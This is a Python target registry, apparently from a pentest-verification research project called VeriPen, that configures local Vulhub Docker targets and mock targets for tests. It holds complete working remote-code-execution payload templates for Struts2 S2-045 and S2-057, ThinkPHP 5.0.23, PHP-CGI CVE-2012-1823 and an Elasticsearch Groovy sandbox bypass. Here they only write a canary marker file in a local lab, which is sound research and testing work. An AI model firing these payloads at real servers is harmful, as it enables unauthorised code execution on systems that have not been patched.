"""Target registry for the VeriPen experiments.

The Vulhub targets are deliberately pinned to the images used in the proposal.
One container is started at a time (the laptop has 8 GB of RAM).  Local mock and
reflection targets are used by the demo and by unit tests.
"""

from __future__ import annotations

from veripen.core.schemas import (
    GroundTruthMode,
    InjectionPoint,
    TargetSpec,
    VulnerabilityType,
)

# S2-045: OGNL in a malformed Content-Type header.  The OGNL fragment builds a
# shell command from {CMD} and {GT_PATH}, runs it, and copies the process output
# into the response.  It is kept as a single string so the oracle can substitute
# the fresh canary expression without changing the exploit structure.
S2_045_TEMPLATE = (
    "%{(#_='multipart/form-data')."
    "(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)."
    "(#_memberAccess?(#_memberAccess=#dm):"
    "((#container=#context['com.opensymphony.xwork2.ActionContext.container'])."
    "(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))."
    "(#ognlUtil.getExcludedPackageNames().clear())."
    "(#ognlUtil.getExcludedClasses().clear())."
    "(#context.setMemberAccess(#dm))))."
    "(#cmd='echo {CMD_SHELL} > {GT_PATH}; cat {GT_PATH}')."
    "(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))."
    "(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd}))."
    "(#p=new java.lang.ProcessBuilder(#cmds))."
    "(#p.redirectErrorStream(true)).(#process=#p.start())."
    "(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()))."
    "(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros))."
    "(#ros.flush())}"
)

# S2-057: OGNL in a URL path.  The namespace is evaluated before the action
# runs, so the payload uses the value-stack context (rather than the action
# context used by S2-045) and returns the command output in the Location
# header.  This target is an extension study; the route is specific to the
# Vulhub showcase image.
S2_057_TEMPLATE = (
    "/struts2-showcase/%24%7B"
    "(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)."
    "(#ct=#request['struts.valueStack'].context)."
    "(#cr=#ct['com.opensymphony.xwork2.ActionContext.container'])."
    "(#ou=#cr.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))."
    "(#ou.getExcludedPackageNames().clear())."
    "(#ou.getExcludedClasses().clear())."
    "(#ct.setMemberAccess(#dm))."
    "(#p=new java.lang.ProcessBuilder({'/bin/bash','-c',"
    "'echo {CMD_SHELL} > {GT_PATH}; cat {GT_PATH}'}))."
    "(#p.redirectErrorStream(true)).(#process=#p.start())."
    "(@org.apache.commons.io.IOUtils@toString(#process.getInputStream()))"
    "%7D/actionChain1.action"
)

TARGETS: dict[str, TargetSpec] = {
    "thinkphp": TargetSpec(
        name="thinkphp",
        description="ThinkPHP 5.0.23 captcha RCE (command injection through system filter)",
        url="http://127.0.0.1:8081/index.php?s=captcha",
        vulnerability_type=VulnerabilityType.COMMAND_INJECTION,
        injection_point=InjectionPoint.RAW_BODY,
        http_method="POST",
        content_type="application/x-www-form-urlencoded",
        payload_template=(
            "_method=__construct&filter[]=system&method=get"
            "&get[]=echo {CMD} > {GT_PATH}; cat {GT_PATH}"
        ),
        encode_command=True,
        container_name="veripen-thinkphp",
        compose_file="docker/thinkphp.yml",
        compose_service="thinkphp",
        healthcheck_url="http://127.0.0.1:8081/",
        ground_truth_mode=GroundTruthMode.DOCKER_FILE,
        tags=["vulhub", "php", "command-injection", "in-scope"],
        notes="The command sits in the get[] form value. encode_command=True URL-encodes the expression and marker path.",
        metadata={
            "command_slot": True,
            "command_slot_template": (
                "_method=__construct&filter[]=system&method=get&get[]={CMD}"
            ),
            "memory_mb": 512,
        },
    ),
    "phpcgi": TargetSpec(
        name="phpcgi",
        description="PHP-CGI 5.4.1 argument injection (CVE-2012-1823)",
        url=(
            "http://127.0.0.1:8082/index.php"
            "?-d+allow_url_include%3don+-d+auto_prepend_file%3dphp://input"
        ),
        vulnerability_type=VulnerabilityType.PHP_CGI_ARG_INJECTION,
        injection_point=InjectionPoint.RAW_BODY,
        http_method="POST",
        content_type="application/x-www-form-urlencoded",
        payload_template="<?php file_put_contents('{GT_PATH}', {CMD}); echo {CMD}; ?>",
        container_name="veripen-phpcgi",
        compose_file="docker/phpcgi.yml",
        compose_service="phpcgi",
        healthcheck_url="http://127.0.0.1:8082/",
        ground_truth_mode=GroundTruthMode.DOCKER_FILE,
        tags=["vulhub", "php", "argument-injection", "in-scope"],
        notes="The request body is executed as PHP through auto_prepend_file=php://input.",
        metadata={"memory_mb": 512},
    ),
    "struts2-s2045": TargetSpec(
        name="struts2-s2045",
        description="Struts2 S2-045 (CVE-2017-5638) Content-Type OGNL injection",
        url="http://127.0.0.1:8083/",
        vulnerability_type=VulnerabilityType.OGNL_INJECTION,
        injection_point=InjectionPoint.HTTP_HEADER,
        parameter_name="Content-Type",
        http_method="GET",
        payload_template=S2_045_TEMPLATE,
        container_name="veripen-struts2-s2045",
        compose_file="docker/struts2-s2045.yml",
        compose_service="struts2-s2045",
        healthcheck_url="http://127.0.0.1:8083/",
        ground_truth_mode=GroundTruthMode.DOCKER_FILE,
        tags=["vulhub", "java", "ognl", "in-scope"],
        notes="The OGNL expression executes a shell command and copies its output to the HTTP response.",
        metadata={"memory_mb": 768},
    ),
    "struts2-s2057": TargetSpec(
        name="struts2-s2057",
        description="Struts2 S2-057 (CVE-2018-11776) URL-path OGNL injection",
        url="http://127.0.0.1:8084",
        vulnerability_type=VulnerabilityType.OGNL_INJECTION,
        injection_point=InjectionPoint.URL_PATH,
        http_method="GET",
        payload_template=S2_057_TEMPLATE,
        container_name="veripen-struts2-s2057",
        compose_file="docker/struts2-s2057.yml",
        compose_service="struts2-s2057",
        healthcheck_url="http://127.0.0.1:8084/struts2-showcase/",
        ground_truth_mode=GroundTruthMode.DOCKER_FILE,
        tags=["vulhub", "java", "ognl", "experimental"],
        notes="Path encoding is deployment-sensitive; included as an extension target, not the primary command-injection result.",
        metadata={"memory_mb": 768, "experimental": True},
    ),
    "elasticsearch": TargetSpec(
        name="elasticsearch",
        description="Elasticsearch 1.4.2 Groovy sandbox RCE (CVE-2015-1427)",
        url="http://127.0.0.1:8085/_search?pretty",
        vulnerability_type=VulnerabilityType.GROOVY_INJECTION,
        injection_point=InjectionPoint.RAW_BODY,
        http_method="POST",
        content_type="application/json",
        payload_template=(
            '{"script_fields":{"veripen":{"script":'
            '"java.lang.Math.class.forName(\'java.lang.Runtime\').getRuntime()'
            '.exec(\'bash -c echo$IFS{CMD_SHELL}$IFS>{GT_PATH};cat$IFS{GT_PATH}\')'
            '.getInputStream().getText()"}}}'
        ),
        container_name="veripen-elasticsearch",
        compose_file="docker/elasticsearch.yml",
        compose_service="elasticsearch",
        healthcheck_url="http://127.0.0.1:8085/",
        ground_truth_mode=GroundTruthMode.DOCKER_FILE,
        tags=["vulhub", "java", "groovy", "experimental"],
        notes=(
            "The Groovy sandbox bypass runs a shell command and returns its output; "
            "the shell command writes and reads an independent marker file. The "
            "harness seeds one document because script_fields evaluate only for hits."
        ),
        metadata={
            "memory_mb": 1024,
            "experimental": True,
            "setup_http": [
                {
                    "method": "PUT",
                    "path": "/veripen/doc/1?refresh=true",
                    "json": {"name": "veripen-seed", "purpose": "script-field evaluation"},
                    "ok_status": [200, 201],
                }
            ],
        },
    ),
}


def get_target(name: str) -> TargetSpec:
    try:
        return TARGETS[name]
    except KeyError as exc:
        raise KeyError(f"unknown target {name!r}; available: {sorted(TARGETS)}") from exc


def list_targets() -> list[TargetSpec]:
    return list(TARGETS.values())


def local_mock_target(port: int, *, mode: str = "vulnerable") -> TargetSpec:
    """A local target used by the demo and tests.

    The mock server does not execute shell commands.  It parses the canary
    expression and marker path, writes the computed sum to the marker path, and
    returns it.  This gives the oracle a real response to inspect and the harness
    an independent ground-truth signal.
    """
    return TargetSpec(
        name=f"mock-{mode}-{port}",
        description=f"Local mock vulnerable target ({mode})",
        url=f"http://127.0.0.1:{port}/vuln",
        vulnerability_type=VulnerabilityType.MOCK,
        injection_point=InjectionPoint.QUERY_PARAM,
        parameter_name="cmd",
        http_method="GET",
        payload_template="; echo {CMD} > {GT_PATH}; cat {GT_PATH}",
        ground_truth_mode=GroundTruthMode.LOCAL_FILE,
        tags=["local", "mock", mode],
        notes="Simulated execution; used for deterministic tests and the offline demo.",
    )


def reflection_target(port: int, *, mode: str = "reflect") -> TargetSpec:
    return TargetSpec(
        name=f"reflection-{mode}-{port}",
        description=f"Local reflection trap ({mode})",
        url=f"http://127.0.0.1:{port}/{mode}",
        vulnerability_type=VulnerabilityType.REFLECTION_TRAP,
        injection_point=InjectionPoint.QUERY_PARAM,
        parameter_name="cmd",
        http_method="GET",
        payload_template="; echo {CMD} > {GT_PATH}; cat {GT_PATH}",
        ground_truth_mode=GroundTruthMode.LOCAL_FILE,
        tags=["local", "reflection", mode],
        notes="Does not execute the command; reflects or evaluates the payload depending on mode.",
    )
